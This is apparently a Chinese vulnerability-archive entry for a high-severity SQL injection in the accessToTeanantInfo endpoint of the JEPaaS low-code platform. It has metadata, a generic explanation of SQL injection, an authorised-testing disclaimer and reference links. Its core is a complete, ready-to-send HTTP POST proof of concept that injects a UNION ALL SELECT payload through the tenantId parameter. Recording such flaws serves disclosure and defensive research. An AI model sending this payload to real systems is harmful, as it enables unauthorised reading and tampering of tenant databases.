---
title: JEPaaS 低代码平台 accessToTeanantInfo SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: JEPaaS
published: '2024-06-19'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/87d4bb34-1988-4882-8f1a-267cd8d391a4
biupoc_url: https://poc.biu.life/ti/a-Oy5CE_IcpKoV8CVA7vPlWUsFVPCmm0zCy59ZXFXz7YjMdVzc7nW8BZDJYnu96EkWASEc5xoN1OYIZ-KGdpLB9LnA7FScPO2_vbuPN2PMPvMf16GA
references:
- https://cn-sec.com/archives/2805382.html
- https://github.com/zan8in/wy876-POC/blob/main/JEPaaS%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%B9%B3%E5%8F%B0/JEPaaS%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%B9%B3%E5%8F%B0document%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E8%87%B4RCE%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2024-46535
- https://www.ddpoc.com/DVB-2024-7181.html
- https://cn-sec.com/archives/tag/jepaas
- https://blog.csdn.net/BJ0808123/article/details/124107772
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.sxxdckj.com/cms/a/JEPaaS-SQL-zhu-ru-lou-dong.html
---

# JEPaaS 低代码平台 accessToTeanantInfo SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/a-Oy5CE_IcpKoV8CVA7vPlWUsFVPCmm0zCy59ZXFXz7YjMdVzc7nW8BZDJYnu96EkWASEc5xoN1OYIZ-KGdpLB9LnA7FScPO2_vbuPN2PMPvMf16GA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：JEPaaS
- **收录日期**：2024-06-19
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /rbac/im/accessToTeanantInfo HTTP/1.1
Content-Type: application/x-www-form-urlencoded

tenantId=1%27%20UNION%20ALL%20SELECT%20NULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CCHR%28113%29%7C%7CCHR%28113%29%7C%7CCHR%28112%29%7C%7CCHR%2898%29%7C%7CCHR%28113%29%7C%7C%28SELECT%20%28CASE%20WHEN%20%28NULL_EQU%28NULL%2CNULL%29%3D1%29%20THEN%201%20ELSE%200%20END%29%20FROM%20DUAL%29%7C%7CCHR%28113%29%7C%7CCHR%28120%29%7C%7CCHR%28118%29%7C%7CCHR%28113%29%7C%7CCHR%28113%29%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%20FROM%20DUAL--%20XKYp
```

独立文件：[`pocs/2024/2024_jepaas-低代码平台-accesstoteanantinfo-sql注入漏洞.http`](../../pocs/2024/2024_jepaas-低代码平台-accesstoteanantinfo-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/87d4bb34-1988-4882-8f1a-267cd8d391a4
- https://cn-sec.com/archives/2805382.html
- https://github.com/zan8in/wy876-POC/blob/main/JEPaaS%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%B9%B3%E5%8F%B0/JEPaaS%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%B9%B3%E5%8F%B0document%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E8%87%B4RCE%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2024-46535
- https://www.ddpoc.com/DVB-2024-7181.html
- https://cn-sec.com/archives/tag/jepaas
- https://blog.csdn.net/BJ0808123/article/details/124107772
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.sxxdckj.com/cms/a/JEPaaS-SQL-zhu-ru-lou-dong.html
